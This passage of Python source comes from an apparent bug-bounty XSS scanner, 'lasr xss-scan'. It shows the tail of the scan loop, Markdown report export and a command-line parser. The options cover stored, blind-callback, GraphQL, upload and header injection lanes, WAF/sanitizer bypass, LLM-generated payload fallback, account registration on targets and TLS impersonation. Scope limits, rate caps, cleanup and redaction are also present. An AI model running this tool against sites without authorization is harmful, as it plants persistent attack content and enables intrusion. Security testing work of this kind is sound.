            self._emit({'kind':'lane','lane':'api','state':'running' if self.config.api_stored else 'skipped'})
            if self.config.api_stored:
                for finding in self.run_api_lane():
                    api_key: tuple[Any, ...] = (
                        finding["url"], finding["parameter"],
                        finding["location"],
                        finding.get("render_url") or "")
                    if api_key in seen_findings:
                        continue
                    seen_findings.add(api_key)  # type: ignore[arg-type]
                    findings.append(finding)
            self._emit({'kind':'lane','lane':'graphql','state':'running' if self.config.graphql_stored else 'skipped'})
            if self.config.graphql_stored:
                for finding in self.run_graphql_lane():
                    gql_key: tuple[Any, ...] = (
                        finding["url"], finding["parameter"],
                        finding["location"],
                        finding.get("render_url") or "")
                    if gql_key in seen_findings:
                        continue
                    seen_findings.add(gql_key)  # type: ignore[arg-type]
                    findings.append(finding)
            self._emit({'kind':'lane','lane':'upload','state':'running' if self.config.upload else 'skipped'})
            if self.config.upload:
                for finding in self.run_upload_lane():
                    up_key: tuple[Any, ...] = (
                        finding["url"], finding["parameter"],
                        finding["location"],
                        finding.get("render_url") or "")
                    if up_key in seen_findings:
                        continue
                    seen_findings.add(up_key)  # type: ignore[arg-type]
                    findings.append(finding)
            # Phase 3 lanes run sequentially after DOM: identity
            # switching mutates the shared browser context.
            self.stats["post_forms"] = len(self._post_forms)
            post_points = [(form_obj, field_name)
                           for form_obj in self._post_forms.values()
                           for field_name in form_obj.injectable_fields()]
            self.stats["post_points"] = len(post_points)
            if self.config.post_forms:
                for form_obj, field_name in post_points:
                    if self.stats["budget_exhausted"]:
                        break
                    finding = self.test_post_point(form_obj, field_name)
                    if finding is None:
                        continue
                    key = (finding["url"], finding["parameter"],
                           finding["location"])
                    if key in seen_findings:
                        continue
                    seen_findings.add(key)
                    findings.append(finding)
            if self.config.stored:
                for form_obj, field_name in post_points:
                    if self.stats["budget_exhausted"]:
                        break
                    if self._stored_plant_count() >= \
                            self.config.max_stored_plants:
                        break
                    finding = self.test_stored_point(form_obj, field_name)
                    if finding is None:
                        continue
                    stored_key: tuple[Any, ...] = (
                        finding["url"], finding["parameter"],
                        finding["location"],
                        finding.get("render_url") or "")
                    if stored_key in seen_findings:
                        continue
                    seen_findings.add(stored_key)  # type: ignore[arg-type]
                    findings.append(finding)
            # Phase 7 postMessage (browser-only) and Phase 8
            # header/cookie lanes, sequential like the identity lanes.
            if self.config.postmessage and self.config.browser:
                for finding in self.run_postmessage_lane():
                    key = (finding["url"], finding["parameter"],
                           finding["location"])
                    if key in seen_findings:
                        continue
                    seen_findings.add(key)
                    findings.append(finding)
            if self.config.headers:
                for finding in self.run_header_lane():
                    hdr_key: tuple[Any, ...] = (
                        finding["url"], finding["parameter"],
                        finding["location"],
                        finding.get("render_url") or "")
                    if hdr_key in seen_findings:
                        continue
                    seen_findings.add(hdr_key)  # type: ignore[arg-type]
                    findings.append(finding)
            # Phase 6 blind lane last: it plants, then waits out the
            # correlation window before correlating callbacks.
            if self.config.blind:
                for finding in self.run_blind_lane(post_points):
                    key = (finding["url"], finding["parameter"],
                           finding["location"])
                    if key in seen_findings:
                        continue
                    seen_findings.add(key)
                    findings.append(finding)
            # Cleanup sweep: POST-probe submissions on stored backends
            # and any plant not covered above.
            for form_obj, field_name in post_points:
                if any(p["endpoint"] == form_obj.action
                       and p["field"] == field_name
                       and p["cleanup_status"] == "pending"
                       for p in self.plants):
                    self._cleanup_plants(form_obj, field_name, form_obj.page_url)
        finally:
            if self._own_confirmer is not None:
                self._own_confirmer.close()
        self.stats["requests"] = self.fetcher.requests
        confirmed = [f for f in findings if f["status"] == "confirmed"]
        suspect = [f for f in findings if f["status"] == "suspect"]
        reflected = [f for f in findings if f["status"] == "reflected"]
        self.stats["confirmed"] = len(confirmed)
        self.stats["suspect"] = len(suspect)
        self.stats["reflected"] = len(reflected)
        return {
            "tool": "lasr xss-scan",
            "started_at": started.isoformat(),
            "finished_at": datetime.now(timezone.utc).isoformat(),
            "seeds": self.config.seeds,
            "scope": list(self.scope.allowed_hosts),
            "config": {
                "max_pages": self.config.max_pages,
                "max_requests": self.config.max_requests,
                "rate": self.config.rate, "depth": self.config.depth,
                "hidden_params": self.config.hidden_params,
                "path_append": self.config.path_append,
                "browser": self.config.browser,
                "dom_lane": self.config.dom_lane,
                "max_dom_points": self.config.max_dom_points,
                "dom_tabs": self.config.dom_tabs,
                "post_forms": self.config.post_forms,
                "stored": self.config.stored,
                "max_stored_plants": self.config.max_stored_plants,
                "api_stored": self.config.api_stored,
                "register": self.config.register,
                "api_config_assisted": bool(self._api_config_data),
                "max_api_render_routes":
                    self.config.max_api_render_routes,
                "max_api_render_interactions":
                    self.config.max_api_render_interactions,
                "bypass": self.config.bypass,
                "max_bypass_attempts": self.config.max_bypass_attempts,
                "blind": self.config.blind,
                "oob_url": self.config.oob_url,
                "oob_listen": self.config.oob_listen,
                "oob_poll_url": self.config.oob_poll_url,
                "oob_poll_interval": self.config.oob_poll_interval,
                "blind_wait": self.config.blind_wait,
                "max_blind_plants": self.config.max_blind_plants,
                "postmessage": self.config.postmessage,
                "max_postmessage_points":
                    self.config.max_postmessage_points,
                "headers": self.config.headers,
                "max_header_points": self.config.max_header_points,
                "graphql_stored": self.config.graphql_stored,
                "max_graphql_mutations":
                    self.config.max_graphql_mutations,
                "upload": self.config.upload,
                "max_upload_plants": self.config.max_upload_plants,
                "max_upload_attempts": self.config.max_upload_attempts,
                "ai_fallback": self.config.ai_fallback,
                "ai_max_calls": self.config.ai_max_calls,
                "ai_max_attempts": self.config.ai_max_attempts,
            },
            "graphql_discovery": self._graphql_discovery,
            "blind_plants": self.blind_plants,
            "blind_poll_error": self._blind_poll_error,
            "blind_note": "pending plants carry nonce and oob_path; "
                          "correlate late callbacks with "
                          "--blind-check <out>/blind-state.jsonl. "
                          "Payloads send nonce, domain, location, "
                          "title, referrer only, never cookies or "
                          "tokens",
            "postmessage_discovery": self._bundle_message_info,
            "api_lane": {
                "enabled": self.config.api_stored,
                "endpoints": [e.public() for e in self._api_endpoints],
                "accounts": self._api_accounts,
                "auth_note": self._api_auth_note,
                "note": "account credentials and tokens are never "
                        "written to reports; labels A/B only",
            },
            "identities": {
                "planter": self._identity_label(self.planter),
                "viewer": self._identity_label(self.viewer),
                "cookie_names": {
                    label: sorted(
                        ((ident_obj.cookies or {}).keys()))
                    for label in ("A", "B")
                    for ident_obj in (
                        [self.identities.get(label)] if self.identities else [None])
                    if ident_obj is not None} | {
                    label: []
                    for label in ("A", "B")
                    if not (self.identities and self.identities.get(label))},
                "note": "cookie/header values are credentials and are "
                        "never written to reports",
            },
            "plants": self.plants,
            "discovery": self.discovery,
            "pages_crawled_urls": crawled,
            "stats": self.stats,
            "confirmed": confirmed,
            "suspect": suspect,
            "reflected": reflected,
        }


# --------------------------------------------------------------------------
# Report export
# --------------------------------------------------------------------------

def render_markdown(report: dict[str, Any]) -> str:
    stats = report["stats"]
    lines = [
        "# LASR XSS scan report",
        "",
        f"- Started: {report['started_at']}",
        f"- Seeds: {', '.join(report['seeds'])}",
        f"- Scope: {', '.join(report['scope'])}",
        f"- Pages crawled: {stats['pages_crawled']}",
        f"- Injection points: {stats['injection_points']}",
        f"- HTTP requests: {stats['requests']}",
        f"- Browser confirms: {stats['browser_confirms']}",
        f"- Confirmed: {stats['confirmed']}, suspect: {stats['suspect']}, "
        f"reflected only: {stats['reflected']}",
        f"- POST forms: {stats.get('post_forms', 0)} "
        f"points={stats.get('post_points', 0)} "
        f"skipped_multipart={stats.get('post_forms_skipped_multipart', 0)} "
        f"skipped_sensitive={stats.get('post_forms_skipped_sensitive', 0)}",
        f"- Stored lane: enabled={stats.get('stored_enabled', False)} "
        f"plants={stats.get('stored_plants', 0)} "
        f"rendered={stats.get('stored_rendered', 0)} "
        f"confirmed={stats.get('stored_confirmed', 0)}",
        f"- Bypass tier-2: enabled={stats.get('bypass_enabled', False)} "
        f"attempts={stats.get('bypass_attempts', 0)} "
        f"confirmed={stats.get('bypass_confirmed', 0)} "
        f"waf_blocked_points={stats.get('waf_blocked_points', 0)}",
        f"- Blind lane: enabled={stats.get('blind_enabled', False)} "
        f"plants={stats.get('blind_plants', 0)} "
        f"callbacks={stats.get('blind_callbacks', 0)} "
        f"confirmed={stats.get('blind_confirmed', 0)} "
        f"pending={stats.get('blind_pending', 0)}",
        f"- postMessage lane: "
        f"enabled={stats.get('postmessage_enabled', False)} "
        f"points={stats.get('postmessage_points', 0)} "
        f"confirmed={stats.get('postmessage_confirmed', 0)}",
        f"- Header/cookie lane: "
        f"enabled={stats.get('headers_enabled', False)} "
        f"points={stats.get('header_points', 0)} "
        f"confirmed={stats.get('header_confirmed', 0)} "
        f"stored_confirmed={stats.get('header_stored_confirmed', 0)}",
        f"- API stored lane: "
        f"enabled={stats.get('api_stored_enabled', False)} "
        f"endpoints={stats.get('api_endpoints_discovered', 0)} "
        f"content={stats.get('api_content_endpoints', 0)} "
        f"accounts_created={stats.get('api_accounts_created', 0)} "
        f"plants={stats.get('api_plants', 0)} "
        f"rendered={stats.get('api_rendered', 0)} "
        f"confirmed={stats.get('api_confirmed', 0)}",
    ]
    api_lane = report.get("api_lane") or {}
    if api_lane.get("enabled"):
        for endpoint in api_lane.get("endpoints") or []:
            lines.append(
                f"- API endpoint: {endpoint['method']} "
                f"{endpoint['path']} kind={endpoint['kind']} "
                f"source={endpoint['source']}")
        for account in api_lane.get("accounts") or []:
            lines.append(
                f"- API account {account.get('label')}: "
                f"registered={account.get('registered')} "
                f"logged_in={account.get('logged_in')} "
                f"cleanup={account.get('cleanup_status')}")
        if api_lane.get("auth_note"):
            lines.append(f"- API auth note: {api_lane['auth_note']}")
    identities = report.get("identities") or {}
    if identities:
        lines.append(
            f"- Identities: planter={identities.get('planter')} "
            f"viewer={identities.get('viewer')} "
            "(values redacted)")
    discovery = report.get("discovery") or {}
    if discovery:
        lines += [
            f"- SPA discovery: bundles={discovery.get('bundles_fetched', 0)} "
            f"routes_bundle={discovery.get('routes_bundle', 0)} "
            f"routes_rendered={discovery.get('routes_rendered', 0)} "
            f"routes_total={discovery.get('routes_total', 0)} "
            f"api_paths={discovery.get('api_paths', 0)}",
            f"- DOM points: {stats.get('dom_points', 0)} "
            f"marker_probed={stats.get('dom_marker_probed', 0)} "
            f"marker_landed={stats.get('dom_marker_landed', 0)} "
            f"marker_inconclusive="
            f"{stats.get('dom_marker_inconclusive', 0)} "
            f"tabs={stats.get('dom_tabs', 1)} "
            f"lane_seconds={stats.get('dom_lane_seconds', 0)}",
        ]
    lines.append("")

    def section(title: str, findings: list[dict[str, Any]]) -> None:
        lines.append(f"## {title} ({len(findings)})")
        lines.append("")
        if not findings:
            lines.append("None.")
            lines.append("")
            return
        for finding in findings:
            lines.append(
                f"### {finding['parameter']} at {finding['url']} "
                f"({finding['location']})")
            lines.append("")
            lines.append(f"- Contexts: {', '.join(finding['contexts'])}")
            if finding.get("type") in ("post-reflected", "stored",
                                       "stored-api", "stored-graphql",
                                       "upload"):
                lines.append(f"- Type: {finding['type']}, "
                             f"form page: {finding.get('page_url')}")
            if finding.get("type") in ("stored", "stored-api",
                                       "stored-graphql", "upload"):
                lines.append(f"- Render URL: {finding.get('render_url')}")
                if finding.get("type") == "stored-api":
                    lines.append(
                        f"- API: {finding.get('method')} "
                        f"source={finding.get('source')} "
                        f"render_via={finding.get('render_via')}")
                lines.append(
                    f"- Planter: {finding.get('planter_identity')}, "
                    f"viewer: {finding.get('viewer_identity')}")
                lines.append("- Cleanup: "
                             f"{finding.get('cleanup_status')}")
            if finding.get("type") == "blind":
                lines.append(f"- Type: blind, callback: "
                             f"{finding.get('callback')}")
            if finding.get("type") == "postmessage":
                lines.append(
                    f"- Type: postmessage, shape: "
                    f"{finding.get('payload_name')}, "
                    f"origin_check_observed="
                    f"{finding.get('origin_check_observed')}, "
                    f"listeners_mined="
                    f"{finding.get('message_listeners_mined')}")
            if finding.get("type") in ("header", "header-stored"):
                lines.append(f"- Type: {finding['type']}, "
                             f"render_url: {finding.get('render_url')}")
            if finding.get("type") == "dom":
                lines.append(f"- Type: dom, route: #/{finding.get('route')}"
                             f", source: {finding.get('source')}")
                if finding.get("marker_landing"):
                    lines.append("- Marker landing: "
                                 f"{finding['marker_landing']}")
            if finding.get("context"):
                lines.append(f"- Confirmed context: {finding['context']}")
            chars = ", ".join(f"{c}={state}" for c, state
                              in finding["chars"].items())
            if chars:
                lines.append(f"- Probe chars: {chars}")
            if finding.get("filter_profile") is not None:
                lines.append(
                    f"- Filter profile: {finding['filter_profile']} "
                    f"tier1_attempts={finding.get('tier1_attempts', 0)} "
                    f"bypass_attempts="
                    f"{finding.get('bypass_attempts', 0)} "
                    f"payload_tier={finding.get('payload_tier')}")
            if finding.get("payload"):
                lines.append(f"- Payload ({finding['payload_name']}): "
                             f"`{finding['payload']}`")
            if finding.get("probe_url"):
                lines.append(f"- Probe URL: {finding['probe_url']}")
            if finding.get("nonce"):
                lines.append(f"- Nonce: {finding['nonce']}")
                lines.append(f"- Signals: {finding['signals']}")
            if finding.get("negative_control"):
                lines.append("- Negative control executed: "
                             f"{finding['negative_control']['executed']}")
            if finding.get("screenshot"):
                lines.append(f"- Screenshot: {finding['screenshot']}")
            lines.append(f"- Timestamp: {finding['timestamp']}")
            lines.append("")

    section("Confirmed XSS", report["confirmed"])
    section("Suspect (negative control also executed)", report["suspect"])
    section("Reflected only (not confirmed)", report["reflected"])
    plants = report.get("plants") or []
    if plants:
        lines.append(f"## Stored plants ({len(plants)})")
        lines.append("")
        for plant in plants:
            lines.append(
                f"- {plant.get('kind')} token={plant.get('token')} "
                f"endpoint={plant.get('endpoint')} "
                f"field={plant.get('field')} "
                f"render={plant.get('render_url')} "
                f"cleanup={plant.get('cleanup_status')}")
        lines.append("")
    blind_plants = report.get("blind_plants") or []
    if blind_plants:
        lines.append(f"## Blind plants ({len(blind_plants)})")
        lines.append("")
        for plant in blind_plants:
            lines.append(
                f"- nonce={plant['nonce']} kind={plant['kind']} "
                f"endpoint={plant['endpoint']} field={plant['field']} "
                f"oob_path={plant['oob_path']} "
                f"status={plant['status']}")
        lines.append("")
    lines.append("Limits: katana, Telegram, and GUI are out of "
                 "scope. Tier-2 bypass is capped per point and "
                 "uses no IP rotation or header spoofing. Stored, "
                 "API, GraphQL, upload, blind, and AI fallback "
                 "lanes are opt-in; --register creates accounts "
                 "on the target.")
    lines.append("")
    return "\n".join(lines)


def write_reports(report: dict[str, Any], out_dir: Path) -> tuple[Path, Path]:
    out_dir.mkdir(parents=True, exist_ok=True)
    stamp = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
    json_path = out_dir / f"xss-scan_{stamp}.json"
    md_path = out_dir / f"xss-scan_{stamp}.md"
    json_path.write_text(json.dumps(report, indent=2, sort_keys=True),
                         encoding="utf-8")
    md_path.write_text(render_markdown(report), encoding="utf-8")
    return json_path, md_path


# --------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------

def add_xss_scan_parser(sub: argparse._SubParsersAction) -> None:
    scan = sub.add_parser(
        "xss-scan", aliases=["xss"],
        epilog="Examples:\n"
               "  lasr xss https://target.example/\n"
               "  lasr xss https://target.example/ --preset deep\n"
               "  lasr xss-scan --url https://target.example/ --preset bounty\n"
               "Presets: quick=reflected+DOM, deep=+stored/api/graphql/"
               "upload/headers (plants content), bounty=deep with "
               "conservative rate. Register/blind always explicit.",
        help="deterministic XSS scanner: crawl, reflect, confirm in browser",
        description="Crawl seed URL(s) within a host allowlist, discover "
                    "injection points, classify reflection contexts, try "
                    "context payloads with a canary nonce, and confirm "
                    "execution in Camoufox via xss_probe. POST forms "
                    "included; stored lane is opt-in (--stored).")
    scan.add_argument("target", nargs="?", default="",
                      help="seed URL (positional, same as --url)")
    scan.add_argument("--tui", action="store_true",
                      help="curses TUI (plain fallback when not a tty)")
    scan.add_argument("--preset", choices=["quick", "deep", "bounty"],
                      default="",
                      help="friendly preset; expanded choices are "
                           "printed before the run")
    scan.add_argument("--url", action="append", default=[],
                      help="seed URL (repeatable)")
    scan.add_argument("--urls-file",
                      help="file with one seed URL per line")
    scan.add_argument("--scope", action="append", default=[],
                      help="in-scope host or *.wildcard (repeatable; "
                           "default: seed hosts)")
    scan.add_argument("--max-pages", type=int, default=50)
    scan.add_argument("--max-requests", type=int, default=500,
                      help="hard HTTP request budget (browser confirms "
                           "counted separately)")
    scan.add_argument("--rate", type=float, default=5.0,
                      help="max requests per second per host")
    scan.add_argument("--depth", type=int, default=3)
    scan.add_argument("--out", default="lasr-xss-scan-out",
                      help="output directory for report and screenshots")
    scan.add_argument("--hidden-params", action="store_true",
                      help="also probe hidden parameters from a built-in "
                           "wordlist (bounded pages, costs requests)")
    scan.add_argument("--path-append", action="store_true",
                      help="also test a path-segment append point per page")
    scan.add_argument("--no-browser", action="store_true",
                      help="reflection-only mode, no browser confirmation "
                           "(also disables the DOM lane)")
    scan.add_argument("--no-dom", action="store_true",
                      help="disable SPA route discovery and the "
                           "fragment/DOM injection lane (on by default "
                           "when the browser is enabled)")
    scan.add_argument("--max-bundles", type=int, default=6,
                      help="max JS bundles fetched for route mining")
    scan.add_argument("--max-routes", type=int, default=80)
    scan.add_argument("--max-dom-points", type=int, default=120,
                      help="max DOM injection points marker-probed")
    scan.add_argument("--dom-wait-ms", type=int, default=2500,
                      help="settle time for rendered discovery and "
                           "DOM marker probes")
    scan.add_argument("--dom-tabs", type=int, default=4,
                      help="parallel DOM-lane tabs in the one shared "
                           "Camoufox (clamped 1..8; 1 is sequential). "
                           "More tabs mean more concurrent load on the "
                           "target: lower it for strict program rate "
                           "rules")
    scan.add_argument("--no-post", action="store_true",
                      help="disable POST form discovery and "
                           "POST-reflected probing (on by default; "
                           "probing submits forms and can create "
                           "records on stored backends)")
    scan.add_argument("--stored", action="store_true",
                      help="enable stored XSS lane: plant markers and "
                           "payloads via POST forms and confirm "
                           "execution as the viewer identity. Opt-in "
                           "because it plants persistent content")
    scan.add_argument("--max-stored-plants", type=int, default=20,
                      help="hard cap on stored submissions per run")
    scan.add_argument("--api-stored", action="store_true",
                      help="enable API/JSON stored XSS lane: discover "
                           "API content endpoints, plant via JSON as "
                           "identity A, confirm execution as viewer "
                           "B. Opt-in because it plants persistent "
                           "content")
    scan.add_argument("--register", action="store_true",
                      help="with --api-stored: create two throwaway "
                           "accounts A/B on the target and log in. "
                           "WARNING: this creates real accounts on "
                           "the target; credentials stay in memory")
    scan.add_argument("--api-config", default="",
                      help="JSON file with operator API mapping "
                           "(register/login paths, endpoints with "
                           "fields and render_routes, "
                           "token_storage_key, extra_fields). "
                           "Assisted mode, labelled in the report")
    scan.add_argument("--max-api-endpoints", type=int, default=12,
                      help="max API content endpoints tested")
    scan.add_argument("--max-api-render-routes", type=int, default=24,
                      help="max discovered routes checked as viewer "
                           "for one API field's stored render, ranked "
                           "by content keywords")
    scan.add_argument("--max-api-render-interactions", type=int,
                      default=12,
                      help="max search/filter plus pagination/"
                           "load-more steps per render route, "
                           "replayed for confirmation")
    scan.add_argument("--identity-a", default="",
                      help="planter identity: cookie string, header "
                           "line/file, Playwright storageState.json, or "
                           "<sessions.json>:<actor> (values are "
                           "credentials, never printed)")
    scan.add_argument("--identity-b", default="",
                      help="viewer identity for stored confirmation: "
                           "cookie string, header line/file, Playwright "
                           "storageState.json, or <sessions.json>:<actor> "
                           "(default: fresh anonymous session)")
    scan.add_argument("--identify",
                      default=os.environ.get("LASR_XSS_IDENTIFY")
                      or "X-Bug-Bounty: Ini-Amin",
                      help="identification header always sent, 'Name: value'")
    scan.add_argument("--proxy", default="",
                      help="HTTP/HTTPS/SOCKS5 proxy URL for HTTP "
                           "requests and Camoufox (e.g. "
                           "http://127.0.0.1:8080 or "
                           "socks5h://127.0.0.1:1080)")
    scan.add_argument("--tls-impersonate", default="",
                      help="optional curl_cffi browser TLS profile "
                           "(e.g. chrome, firefox, safari; falls back "
                           "to urllib if curl_cffi is not installed)")
    scan.add_argument("--user-agent", default="",
                      help="custom HTTP User-Agent header (default: "
                           "LASR-xss-scan/1.0, or browser profile UA "
                           "when --tls-impersonate is set)")
    scan.add_argument("--timeout", type=float, default=10.0)
    scan.add_argument("--max-payloads", type=int, default=8,
                      help="max payload attempts per injection point")
    scan.add_argument("--no-bypass", action="store_true",
                      help="disable tier-2 sanitizer/WAF bypass "
                           "variants (on by default; they run only "
                           "after tier-1 fails on a proven "
                           "reflection/render or WAF block)")
    scan.add_argument("--blind", action="store_true",
                      help="enable blind XSS lane: plant callback "
                           "payloads and confirm on nonce callback. "
                           "Requires --oob-url or --oob-listen. "
                           "Payloads send nonce/domain/location/"
                           "title/referrer only, never cookies")
    scan.add_argument("--oob-url", default="",
                      help="operator callback base URL for blind "
                           "payloads (e.g. https://oob.example.com)")
    scan.add_argument("--oob-poll-url", default="",
                      help="JSON callback-log URL polled to confirm "
                           "external --oob-url blind plants "
                           "(default <oob-url>/__lasr/callbacks; "
                           "auth via LASR_OOB_POLL_TOKEN env)")
    scan.add_argument("--oob-poll-interval", type=float, default=2.0,
                      help="seconds between OOB callback-log polls")
    scan.add_argument("--oob-listen", type=int, default=0,
                      help="run a local OOB callback listener on "
                           "127.0.0.1:<port> (lab/self-hosted)")
    scan.add_argument("--blind-wait", type=float, default=30.0,
                      help="seconds to wait for blind callbacks "
                           "after planting")
    scan.add_argument("--max-blind-plants", type=int, default=20)
    scan.add_argument("--blind-check", default="",
                      help="correlate late blind callbacks from a "
                           "blind-state.jsonl file and exit")
    scan.add_argument("--no-postmessage", action="store_true",
                      help="disable postMessage DOM lane (on by "
                           "default with browser; browser-only, "
                           "plants nothing)")
    scan.add_argument("--max-postmessage-points", type=int, default=12)
    scan.add_argument("--headers", action="store_true",
                      help="enable header/cookie injection lane "
                           "(opt-in: extra requests per page, values "
                           "can land in server logs; session cookies "
                           "never probed)")
    scan.add_argument("--max-header-points", type=int, default=40)
    scan.add_argument("--graphql-stored", action="store_true",
                      help="enable GraphQL stored XSS lane: discover "
                           "endpoint, introspect mutations, plant "
                           "content fields as A, confirm as B. "
                           "Opt-in, plants persistent content")
    scan.add_argument("--graphql-endpoint", action="append",
                      default=[],
                      help="GraphQL endpoint path or URL (repeatable, "
                           "assisted mode)")
    scan.add_argument("--max-graphql-mutations", type=int, default=12)
    scan.add_argument("--upload", action="store_true",
                      help="enable multipart SVG/HTML upload lane "
                           "(opt-in, plants files; svg/html/txt only, "
                           "never server code)")
    scan.add_argument("--max-upload-plants", type=int, default=20)
    scan.add_argument("--max-upload-attempts", type=int, default=12)
    scan.add_argument("--ai-fallback", action="store_true",
                      help="enable AI payload fallback after tier-1 "
                           "and tier-2 fail (opt-in; sanitized "
                           "context to LASR_LLM_* provider, model "
                           "from env, no hardcoded model)")
    scan.add_argument("--ai-max-calls", type=int, default=2,
                      help="max LLM calls per scan for AI fallback")
    scan.add_argument("--ai-max-attempts", type=int, default=12,
                      help="max AI payload attempts per point")
    add_katana_arguments(scan)
    add_alert_arguments(scan)
    scan.add_argument("--max-bypass-attempts", type=int, default=24,
                      help="max tier-2 bypass attempts per point "
                           "(stored/API plants also count against "
                           "--max-stored-plants)")


def cmd_blind_check(path: str, poll_url: str = "",
                    oob_url: str = "") -> int:
    plants: dict[str, dict[str, Any]] = {}
    callbacks: dict[str, dict[str, Any]] = {}
    for line in Path(path).read_text(encoding="utf-8").splitlines():
        if not line.strip():
            continue
        record = json.loads(line)
        if record.get("kind") == "plant":
            plants[record["nonce"]] = record
        elif record.get("kind") == "callback":
            callbacks.setdefault(record["nonce"], record)
    if poll_url or oob_url:
        client = OobPollClient(OobPollConfig.from_env(
            oob_url=oob_url, poll_url=poll_url))
        result = client.poll(list(plants), wait_seconds=0)
        for nonce, callback in result.matched.items():
            callbacks.setdefault(nonce, callback)
        if result.error:
            print(f"blind-check poll error: {result.error}",
                  file=sys.stderr)
    matched = 0
    for nonce, plant in plants.items():
        matched_cb: dict[str, Any] | None = callbacks.get(nonce)
        status = "CONFIRMED" if matched_cb else "pending"
        if matched_cb:
            matched += 1
        print(terminal_safe(f"{status} nonce={nonce} kind={plant.get('kind')} "
                            f"endpoint={plant.get('endpoint')} "
                            f"field={plant.get('field')}"
                            + (f" callback_location={matched_cb.get('location')} "
                               f"source_ip={matched_cb.get('source_ip')} "
                               f"at={matched_cb.get('timestamp')}"
                               if matched_cb else "")))
    print(f"blind-check: {matched}/{len(plants)} plants called back")
    return 0


def cmd_xss_scan(args: argparse.Namespace) -> int:
    if getattr(args, "blind_check", ""):
        return cmd_blind_check(
            args.blind_check,
            poll_url=getattr(args, "oob_poll_url", ""),
            oob_url=getattr(args, "oob_url", ""))
    for line in expand_preset(args):
        print(line)
    seeds = list(args.url)
    if getattr(args, "target", ""):
        seeds.insert(0, args.target)
    if args.urls_file:
        seeds.extend(line.strip() for line in
                     Path(args.urls_file).read_text(
                         encoding="utf-8").splitlines()
                     if line.strip() and not line.strip().startswith("#"))
    if not seeds:
        print("lasr xss-scan: pass --url or --urls-file", file=sys.stderr)
        return 2
    if getattr(args, "katana", False):
        try:
            feed = run_katana(seeds, list(args.scope),
                              katana_config_from_args(args))
        except KatanaNotFoundError as exc:
            print(f"lasr xss-scan: {exc}", file=sys.stderr)
            return 2
        seeds = feed.seeds
        print(f"katana urls={len(feed.discovered)} seeds={len(seeds)}")
    try:
        identify = parse_identify_header(args.identify)
        config = XssScanConfig(
            seeds=seeds, scope_hosts=list(args.scope),
            max_pages=max(1, args.max_pages),
            max_requests=max(1, args.max_requests),
            rate=args.rate, depth=max(0, args.depth),
            out_dir=Path(args.out), hidden_params=args.hidden_params,
            path_append=args.path_append, browser=not args.no_browser,
            dom_lane=not args.no_dom,
            max_bundles=max(0, args.max_bundles),
            max_routes=max(1, args.max_routes),
            max_dom_points=max(0, args.max_dom_points),
            dom_wait_ms=max(0, min(args.dom_wait_ms, 5000)),
            dom_tabs=args.dom_tabs,
            post_forms=not args.no_post, stored=args.stored,
            max_stored_plants=args.max_stored_plants,
            api_stored=args.api_stored, register=args.register,
            api_config=args.api_config,
            max_api_endpoints=max(0, args.max_api_endpoints),
            max_api_render_routes=args.max_api_render_routes,
            max_api_render_interactions=(
                args.max_api_render_interactions),
            identity_a=args.identity_a, identity_b=args.identity_b,
            bypass=not args.no_bypass,
            max_bypass_attempts=args.max_bypass_attempts,
            blind=args.blind, oob_url=args.oob_url,
            oob_listen=args.oob_listen,
            oob_poll_url=args.oob_poll_url,
            oob_poll_interval=args.oob_poll_interval,
            blind_wait=args.blind_wait,
            max_blind_plants=args.max_blind_plants,
            postmessage=not args.no_postmessage,
            max_postmessage_points=args.max_postmessage_points,
            headers=args.headers,
            max_header_points=args.max_header_points,
            graphql_stored=args.graphql_stored,
            graphql_endpoints=list(args.graphql_endpoint),
            max_graphql_mutations=args.max_graphql_mutations,
            upload=args.upload,
            max_upload_plants=args.max_upload_plants,
            max_upload_attempts=args.max_upload_attempts,
            ai_fallback=args.ai_fallback,
            ai_max_calls=args.ai_max_calls,
            ai_max_attempts=args.ai_max_attempts,
            identify=identify, timeout=args.timeout,
            max_payloads_per_point=max(1, args.max_payloads),
            proxy_url=args.proxy,
            tls_impersonate=args.tls_impersonate,
            user_agent=args.user_agent)
        config.scope()  # validate early with a clean error
        tui_state = None
        if getattr(args, "tui", False):
            tui_state = TuiState(
                target=seeds[0], preset=getattr(args, "preset", ""),
                scope=",".join(args.scope) or "seed hosts",
                rate=args.rate)
            config.progress_callback = tui_state.apply
    except ValueError as exc:
        print(f"lasr xss-scan: {exc}", file=sys.stderr)
        return 2
    if tui_state is not None:
        report = run_tui(tui_state, lambda: XssScanner(config).run())
    else:
        report = XssScanner(config).run()
    json_path, md_path = write_reports(report, config.out_dir)
    alert_cfg = alert_config_from_args(args)
    if alert_cfg.telegram or alert_cfg.webhook:
        for result in send_confirmed_alerts(report, alert_cfg):
            print(f"alert {result.get('channel')} "
                  f"{result.get('status')}")
    stats = report["stats"]
    discovery = report.get("discovery") or {}
    if discovery.get("routes_total"):
        print(f"discovery routes={discovery['routes_total']} "
              f"(bundle={discovery['routes_bundle']} "
              f"rendered={discovery['routes_rendered']}) "
              f"dom_points={stats.get('dom_points', 0)} "
              f"dom_landed={stats.get('dom_marker_landed', 0)}")
    print(f"pages={stats['pages_crawled']} "
          f"injection_points={stats['injection_points']} "
          f"requests={stats['requests']} "
          f"browser_confirms={stats['browser_confirms']} "
          f"reflected={stats['reflected']} "
          f"confirmed={stats['confirmed']} suspect={stats['suspect']}")
    if stats.get("stored_enabled") or stats.get("post_forms"):
        print(f"post_forms={stats.get('post_forms', 0)} "
              f"post_points={stats.get('post_points', 0)} "
              f"stored_plants={stats.get('stored_plants', 0)} "
              f"stored_confirmed={stats.get('stored_confirmed', 0)}")
    if stats.get("api_stored_enabled"):
        print(f"api_endpoints={stats.get('api_endpoints_discovered', 0)} "
              f"api_content={stats.get('api_content_endpoints', 0)} "
              f"accounts={stats.get('api_accounts_created', 0)} "
              f"api_plants={stats.get('api_plants', 0)} "
              f"api_rendered={stats.get('api_rendered', 0)} "
              f"api_confirmed={stats.get('api_confirmed', 0)}")
    if stats.get("blind_enabled"):
        print(f"blind_plants={stats.get('blind_plants', 0)} "
              f"blind_callbacks={stats.get('blind_callbacks', 0)} "
              f"blind_confirmed={stats.get('blind_confirmed', 0)} "
              f"blind_pending={stats.get('blind_pending', 0)}")
    if stats.get("postmessage_enabled"):
        print(f"postmessage_points="
              f"{stats.get('postmessage_points', 0)} "
              f"postmessage_confirmed="
              f"{stats.get('postmessage_confirmed', 0)}")
    if stats.get("graphql_enabled"):
        print(f"graphql_endpoints={stats.get('graphql_endpoints', 0)} "
              f"graphql_mutations={stats.get('graphql_mutations', 0)} "
              f"graphql_plants={stats.get('graphql_plants', 0)} "
